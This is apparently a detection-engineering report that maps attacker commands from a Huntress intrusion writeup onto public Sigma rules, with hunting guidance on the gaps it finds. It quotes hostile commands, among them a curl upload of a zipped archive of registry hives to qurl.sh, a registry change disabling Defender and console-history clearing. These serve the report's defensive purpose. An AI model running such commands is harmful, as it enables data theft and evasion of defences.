---
title: Hunting for net user, a behavior only partly covered by public Sigma rules
date: 2026-12-24
type: report
description: 13 behaviors from Huntress, replayed against public Sigma rules. Four without an alerting rule.
tags:
  - cybersecurity
  - threathunting
  - windows
reports:
  - 2026-12-15-huntress-a-terminalfix-lure-to-hands-on-keyboard-intrusion
programs:
  - net.exe
  - curl.exe
  - nltest.exe
  - reg.exe
  - attrib.exe
  - pythonw.exe
  - tasklist.exe
  - cmd.exe
assisted: false
sigma: 7e5653f48a85fd2e12f79f2ead7451776e49dce0
---

Huntress published [A TerminalFix Lure to Hands-on-Keyboard Intrusion](https://www.huntress.com/blog/terminalfix-lure-hands-on-keyboard-intrusion) on December 15, 2026. HuntDeck found 13 behaviors in it that can be tested, and replayed them against 2,358 public Sigma rules. Of those, nine trigger an alerting rule, two trigger only low-level or hunting rules, one depends on detail the report leaves out and one is cut too short in the report to test.

## What was reported

In the publisher's words:

> A fake Cloudflare check led to a signed-binary sideload, SYSTEM in under two hours, and stolen registry hives. Here is how the Huntress SOC contained it.

## What public rules miss

### net user

```text
net user /domain
```

This one is conditional. [Suspicious SYSTEM User Process Creation](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/process_creation/proc_creation_win_susp_system_user_anomaly.yml) ([KQL](https://cybrintl.github.io/huntdeck/rules/?q=2617e7ed-adb7-40ba-b0f3-8f9945fe6c09)) by Florian Roth (Nextron Systems) may fire, but the answer turns on the integrity level and the account, which the report does not give. HuntDeck has it from three reports, the first from October 30, 2023.

**Baseline.** Drive mappings in logon scripts and help desk work. It ran on three of the seven clean Windows machines that HuntDeck compares with.

**Worth a look.** Several account, group and domain queries from one session within a few minutes, or group membership changes made from a host that is not used for administration.

**Where to look.** You need process creation with the full command line: Security event 4688, with "Include command line in process creation events" enabled; Sysmon event 1; Defender XDR DeviceProcessEvents. Event 4688 omits the command line by default. Confirm the policy before reading an empty result as good news. Strings worth searching together: `net`, `/domain` and `user`.

### Compress-Archive

```text
Compress-Archive -Path "C:\Users\Public\*.hive" -DestinationPath "C:\Users\Public\123.zip"
```

Only [Compress-Archive Cmdlet Execution](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules-threat-hunting/windows/powershell/powershell_script/posh_ps_compress_archive_usage.yml) by Timur Zinniatullin fires, and it is published as a hunting rule. It will not page anyone in a normal deployment.

**Where to look.** You need PowerShell script block text: Microsoft-Windows-PowerShell/Operational event 4104, with script block logging enabled. Without the policy, Windows only logs blocks it already considers suspicious. Strings worth searching together: `Compress-Archive`, `-DestinationPath` and `Public\123.zip`.

Published content on the same behavior, matched by text and not evaluated here:

- Splunk hunt: [PowerShell 4104 Hunting](https://github.com/splunk/security_content/blob/develop/detections/endpoint/powershell_4104_hunting.yml), which also names `compress-archive`
- Splunk rule: [Windows Archive Collected Data via Powershell](https://github.com/splunk/security_content/blob/develop/detections/endpoint/windows_archive_collected_data_via_powershell.yml), which also names `compress-archive`
- Elastic rule: [GenAI Process Performing Encoding/Chunking Prior to Network Activity](https://github.com/elastic/detection-rules/blob/main/rules/cross-platform/defense_evasion_genai_process_encoding_prior_to_network_activity.toml), which also names `compress-archive`
- HEARTH hunt: [H038: Threat actors are using PowerShell's Compress-Archive cmdlet to compress stolen victim data into ZIP archives...](https://github.com/THORCollective/HEARTH/blob/main/Flames/H038.md), which also names `compress-archive`
- HEARTH hunt: [H266: An operator with SYSTEM on a Windows host skips LSASS entirely and takes the credentials off disk instead:...](https://github.com/THORCollective/HEARTH/blob/main/Flames/H266.md), which also names `compress-archive`

### curl qurl.sh

```text
curl.exe -T ... https://qurl.sh -k
```

Only [Potential Data Exfiltration Via Curl.EXE](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules-threat-hunting/windows/process_creation/proc_creation_win_curl_fileupload.yml) ([KQL](https://cybrintl.github.io/huntdeck/rules/?q=00bca14a-df4e-4649-9054-3f2aa676bc04)) by Florian Roth (Nextron Systems) fires, and it is published as a hunting rule. It will not page anyone in a normal deployment. The nearest rule is [File Download From IP URL Via Curl.EXE](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/process_creation/proc_creation_win_curl_download_direct_ip_exec.yml) ([KQL](https://cybrintl.github.io/huntdeck/rules/?q=9cc85849-3b02-4cb5-b371-3a1ff54f2218)) by Nasreddine Bencherchali (Nextron Systems). It wants the command line to match `://[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}`, and the reported text does not.

**Baseline.** Developer machines and some agents. It ships with Windows, so its presence means nothing.

**Worth a look.** Output written to ProgramData, Temp or Public, uploads by POST or PUT, and use by accounts that do not write code.

## What public rules catch

Check that these are deployed before spending time on the gaps.

| Reported | Earliest rule that fires | KQL | Level | Rule created |
| --- | --- | --- | --- | --- |
| `net group "Domain admins" /DOMAIN` | [Suspicious Group And Account Reconnaissance Activity Using Net.EXE](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/process_creation/proc_creation_win_net_groups_and_accounts_recon.yml) | [KQL](https://cybrintl.github.io/huntdeck/rules/?q=d95de845-b83c-4a9a-8a6a-4fc802ebf6c0) | medium | 2019-01-16 |
| `nltest /dclist:` and one similar | [Potential Recon Activity Via Nltest.EXE](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/process_creation/proc_creation_win_nltest_recon.yml) | [KQL](https://cybrintl.github.io/huntdeck/rules/?q=5cc90652-4cbd-4241-aa3b-4b462fa5a248) | medium | 2021-07-24 |
| `REG ADD "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v DisableAntiSp ...` | [Disable Windows Defender Functionalities Via Registry Keys](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/registry/registry_set/registry_set_windows_defender_tamper.yml) | [KQL](https://cybrintl.github.io/huntdeck/rules/?q=0eb46774-f1ab-4a74-8238-1155855f2263) | high | 2022-08-01 |
| `attrib +h +s '$($pwd)\251';` | [Hiding Files with Attrib.exe](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/process_creation/proc_creation_win_attrib_hiding_files.yml) | [KQL](https://cybrintl.github.io/huntdeck/rules/?q=4281cb20-2994-4580-aa63-c8b86d019934) | medium | 2019-01-16 |
| `tasklist \| findstr bin.exe` | [Recon Command Output Piped To Findstr.EXE](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/process_creation/proc_creation_win_findstr_recon_pipe_output.yml) | [KQL](https://cybrintl.github.io/huntdeck/rules/?q=ccb5742c-c248-4982-8c5c-5571b9275ad3) | medium | 2023-07-06 |
| `[Microsoft.PowerShell.PSConsoleReadLine]::ClearHistory() ; Clear-History ; R ...` | [Clearing Windows Console History](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/powershell/powershell_script/posh_ps_clearing_windows_console_history.yml) | none | high | 2021-11-25 |
| `HKCU:\Software\Microsoft\Windows\CurrentVersion\Run` | [CurrentVersion Autorun Keys Modification](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/registry/registry_set/registry_set_asep_reg_keys_modification_currentversion.yml) | [KQL](https://cybrintl.github.io/huntdeck/rules/?q=20f0ee37-5942-4e45-b7d5-c5b5db9df5cd) | medium | 2019-10-25 |
| `cmd /c curl -T C:\Users\Public\123.zip https://qurl.sh -k` | [Usage Of Web Request Commands And Cmdlets](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/process_creation/proc_creation_win_susp_web_request_cmd_and_cmdlets.yml) | [KQL](https://cybrintl.github.io/huntdeck/rules/?q=9fc51a3c-81b3-4fa7-b35f-7c02cf10fd2d) | medium | 2019-10-24 |

The KQL runs in Microsoft Defender XDR, and in Microsoft Sentinel when the Defender tables are connected. It is the Sigma rule in another language, translated by pySigma.

ATT&CK techniques taken from the tags on the matching Sigma rules: [T1003](https://attack.mitre.org/techniques/T1003/), [T1007](https://attack.mitre.org/techniques/T1007/), [T1016](https://attack.mitre.org/techniques/T1016/), [T1018](https://attack.mitre.org/techniques/T1018/), [T1021.002](https://attack.mitre.org/techniques/T1021/002/), [T1027](https://attack.mitre.org/techniques/T1027/), [T1049](https://attack.mitre.org/techniques/T1049/), [T1057](https://attack.mitre.org/techniques/T1057/), [T1059.001](https://attack.mitre.org/techniques/T1059/001/), [T1069.001](https://attack.mitre.org/techniques/T1069/001/), [T1069.002](https://attack.mitre.org/techniques/T1069/002/), [T1070](https://attack.mitre.org/techniques/T1070/).

## Limits

A match means the rule logic is true for the text in the report. It does not mean the rule is deployed, tuned or enabled where you work.

Compiled by [HuntDeck](https://cybrintl.github.io/huntdeck/), an open-source pipeline, from public reporting and [SigmaHQ commit 7e5653f](https://github.com/SigmaHQ/sigma/tree/7e5653f48a85fd2e12f79f2ead7451776e49dce0). Sigma rules are credited to their authors under the Detection Rule License. The [method](https://cybrintl.github.io/huntdeck/method/) explains how each verdict is reached.
